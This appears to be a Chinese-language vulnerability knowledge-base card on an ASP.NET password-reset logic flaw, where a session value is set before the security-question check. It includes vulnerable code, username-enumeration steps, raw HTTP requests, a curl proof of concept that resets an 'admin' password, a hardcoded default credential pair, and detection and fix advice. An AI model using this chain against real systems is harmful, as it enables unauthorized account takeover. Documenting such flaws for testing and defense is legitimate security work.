---
id: web-generic-auth-password-reset-session-set-before-security-check
title: 任意用户密码重置：找回密码第一步在密保校验前把 UID 写入 Session，第二步仅凭 Session 改密
type: scenario
domain: web
path: web/generic/auth
technique: password-reset-session-set-before-security-check
aliases:
- 找回密码 Session 提前写入
- 密保校验失败仍可重置
- Session 越权改密
- 任意用户密码重置
- ASP.NET 找回密码逻辑漏洞
- Mbyz 校验前设置 Session
tags:
- web
- auth
- password-reset
- account-takeover
- session
- security-question
- dotnet
- aspnet
- logic-flaw
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-13'
updated: '2026-11-13'
verification:
  verified_by: verifier-V701
  verified_at: '2026-11-13T20:23:33+08:00'
  notes: 已对照原文全文与全部 30 张图核对：图 15 反编译代码证实 Session["yhm"]=UID 在 Mbyz 密保校验之前（红箭头标注），图 16 第二步 UpPwd(xmm, Session["yhm"], "1") 且未校验 Pwdyes，卡内两段代码与截图逐行一致（wt/da/wt2/da2/wt3/da3、GetPeo、==3、Pwdyes=null）；图 05/06 用户名枚举响应“不存在该用户名”/“密保验证失败”、图 07 xmm=Li123456! 返回 ok 均属实。逐项核销 skipped：NoLogin 硬编码 ces/a123456(图17)、上传只演示 .txt 落地(图20/22/23)且原扩展名上传已有既有卡、文件删除仅删自传 favicon_170709.txt(图21/23)无目录穿越证明、SQLi 仅 pc=1' 语法错误页(图29)未打数据，跳过判断成立，无需 needs_extraction。dedup 14 个 related 均为不同机制(step 参数跳过/响应篡改/token 不绑定等)，无同链重复。原文未标版本(仅 IIS/8.5、MVC 5.2 指纹)，未设置 affected_versions；未本机复跑。
---

## 一句话结论

找回密码被实现成两步时，如果第一步在查询到用户后、**还没校验密保答案之前**就执行 `Session["yhm"] = UID`，而第二步重置密码只读取 `Session["yhm"]` 并调用 `UpPwd(xmm, sessionUser, ...)`，那么攻击者只要先提交目标用户名（密保答案随便填、失败也无所谓），再提交新密码即可重置任意账户口令——密保校验失败只影响第一步的返回值，不影响已经写入的会话状态。

## 原理

- **多步找回的正常不变量**：只有“账号存在 + 身份验证（密保/短信/邮箱）通过”之后，服务端才应写入可执行改密的状态（会话标记或一次性 reset token），并且第二步必须校验该状态与目标用户绑定。
- **漏洞代码**（ASP.NET MVC 示例）：
  ```csharp
  string ucode = base.Request.Form["yhm"];
  string wt = base.Request.Form["wt1"];  string da = base.Request.Form["da1"];
  // ... wt2/da2/wt3/da3 同理
  DataTable peo = this.user.GetPeo(ucode);
  if (peo == null || peo.Rows.Count <= 0)
  {
      return base.Content("不存在该用户名！");
  }
  base.Session["yhm"] = peo.Rows[0]["UID"].ToString();   // 在密保校验之前就写入会话
  if (this.user.Mbyz(peo.Rows[0]["UID"].ToString(), wt, da, wt2, da2, wt3, da3) == 3)
  {
      base.Session["Pwdyes"] = true;
      return base.Content("ok");
  }
  return base.Content("密保验证失败！");
  ```
  关键缺陷有两个：①`Session["yhm"]` 在 `Mbyz`（密保校验）**之前**赋值，校验失败也不会回滚；②第二步重置只依赖这个会话值。
- **第二步代码**：
  ```csharp
  string xmm = SecretTools.Md5Encrypt(base.Request.Form["xmm"]);
  if (this.user.UpPwd(xmm, base.Session["yhm"].ToString(), "1") > 0)
  {
      base.Session["Pwdyes"] = null;
      return base.Content("ok");
  }
  return base.Content("密码重置失败！");
  ```
  它没有检查 `Session["Pwdyes"]` 是否真的为 true，也没有校验密保是否通过，直接用 `Session["yhm"]` 定位用户并覆盖密码。
- **攻击链为什么成立**：第一步的“用户存在”检查与“身份校验”被错误地合并成一次会话写入——攻击者只需要“用户存在”这一条件，密保答案可以是错的（响应显示“密保验证失败！”），但 `Session["yhm"]` 已经是受害者的 UID；同一 `ASP.NET_SessionId` Cookie 再请求第二步，`UpPwd` 就把密码改成攻击者指定值。整个链只依赖服务端会话，不依赖任何客户端可篡改字段，因此比“改 step 参数/改响应包”类更稳定。
- **附带的信息泄露**：第一步对不存在用户返回“不存在该用户名！”，对存在用户返回“密保验证失败！”，构成用户名枚举；先枚举出有效账号再打第二步即可。
- **同类扩展**：任何“验证尚未完成就先把身份/目标写入 Session 或签发票据”的流程都同构——例如第二步只检查“Session 里有没有值”而不检查“验证结果标记”；修复时应把会话写入放在验证成功之后，且改密前再次校验验证标记。
- **为什么常见**：开发者把“查询用户 + 设置会话”当作流程初始化，把“密保校验”当作给前端看的提示；会话写入与校验结果解耦，测试时如果只关注响应文案（失败）而不继续发第二步，就会漏掉。

## 触发条件

- 目标为多步找回密码流程（示例 ASP.NET MVC/IIS 系统），第一步接收用户名/密保答案并在服务端写会话，第二步单独提交新密码。
- 第一步在身份验证通过前就写入可被第二步使用的会话值（或该值在校验失败时未清除）。
- 第二步重置接口只凭该会话值更新密码，不校验验证标记、不要求旧密码或一次性 token。
- 攻击者能访问两个接口并保持同一会话 Cookie；知道目标用户名（可枚举）。
- 系统未对找回接口做额外风控（图形验证码只保护登录页、无频率限制也不影响本链）。

## 利用步骤

1. 枚举用户名：向第一步接口提交 `yhm=猜测值` 与任意密保答案，观察响应——返回“不存在该用户名！”说明账号不存在，返回“密保验证失败！”说明账号存在（示例中枚举出账户 1）。
2. 用同一会话 ID 向第一步提交目标用户名，密保答案随便填（无需正确）：
   ```http
   POST /Common/<findpwd_step1> HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   Cookie: ASP.NET_SessionId=<保持同一会话>

   yhm=admin&wt1=&da1=&wt2=&da2=&wt3=&da3=
   ```
   响应可能仍是“密保验证失败！”，但服务端已执行 `Session["yhm"]=目标UID`。
3. 立刻用同一 Cookie 向第二步提交新密码：
   ```http
   POST /Common/<reset_step2> HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   Cookie: ASP.NET_SessionId=<同一会话>

   xmm=NewPass123!
   ```
   响应 `ok` 即密码已被覆盖。
4. 用目标用户名 + 新密码登录验证；成功后停止并记录证据。
5. 若第二步还有 `sj` 等随机参数，按页面 JS 原样带上即可，不影响链路。

## PoC

最小请求骨架（端点名/参数按目标实际接口替换；原文接口路径被打码）：

```bash
# 1) 同一 cookie jar 内先“初始化”目标用户（密保答案故意错误）
curl -s -c cj -b cj 'http://target/Common/<findpwd_step1>' \
  --data 'yhm=admin&wt1=&da1=&wt2=&da2=&wt3=&da3='
# 响应可能是“密保验证失败！”，但服务端 Session 已写入目标 UID

# 2) 同一会话直接重置密码
curl -s -b cj 'http://target/Common/<reset_step2>' --data 'xmm=NewPass123!'
# 响应 ok

# 3) 用新密码登录
```

说明：原文为 .NET（Server: Microsoft-IIS/8.5、X-AspNetMvc-Version: 5.2）系统，截图显示重置请求 `xmm=Li123456!` 返回 `ok` 后成功登录；接口路径与参数名在原文中被打码，以上以占位符表示。未在本机复跑。

## 变体与关联

- 变体：同一模式出现在“验证码校验前写 Session”“密保题未答完先写用户”等其他步骤；只要第二步只读会话状态即可复现。
- 变体：若第二步还检查 `Session["Pwdyes"]`，可尝试在第一步用正确/错误答案的响应差异或二次请求让标记置位；若服务端把验证标记放在客户端（隐藏字段/响应包），参考 [[web-generic-auth-password-reset-response-tampering-sms-bypass]]、[[web-generic-auth-password-reset-response-tamper-sid-reuse]]。
- 关联：[[web-generic-auth-password-reset-step-param-final-skip-username-cookie]]（客户端 step 跳过）、[[web-generic-auth-password-reset-username-tampering]]（token 与 username 不绑定）、[[web-generic-auth-weak-security-question-reset]]（弱密保答案可猜）、[[web-generic-auth-unauth-update-password-by-id-oldpwd-missing]]（完全无鉴权改密）——本卡不是以上任何一种：密保校验可以失败，漏洞在于会话写入时机与第二步的信任关系。
- 关联（同系统其他问题）：原文还发现 .NET 登录接口硬编码默认账号（`NoLogin` 中 `ces/a123456`），属于硬编码凭据类问题，可参考 [[web-generic-auth-dotnet-login-hardcoded-password-any-user]]。
- 边界：需要服务端保持同一会话（Cookie），若第一步失败会清空 Session 或第二步校验验证标记，则链不成立。

## 检测与防御

- 代码审计：搜索找回密码流程中 `Session[`（或等价会话写入）出现的位置，确认是否在密保/验证码校验成功之后；检查第二步重置接口是否重新校验“验证通过”标记且该标记与目标用户绑定。
- 正确实现：先完成全部身份验证，再生成与用户绑定的一次性 reset token（服务端存储、有有效期、用后即焚）；设置新密码只接受该 token，不接受会话里的“当前用户”；失败路径清除所有中间状态。
- 检测：找回密码第一步出现大量“先失败后立刻改密”的请求对；同一会话在密保验证失败后仍调用重置接口；同一 IP/会话对多个用户名枚举（响应文案差异）。
- 防御：两步接口分离职责并绑定一次性凭证；对用户名枚举做统一响应（“账号不存在”与“密保失败”不要可区分）；限制频率与异常流程告警；上线前用“错误密保答案 + 直接第二步”的用例做回归测试。
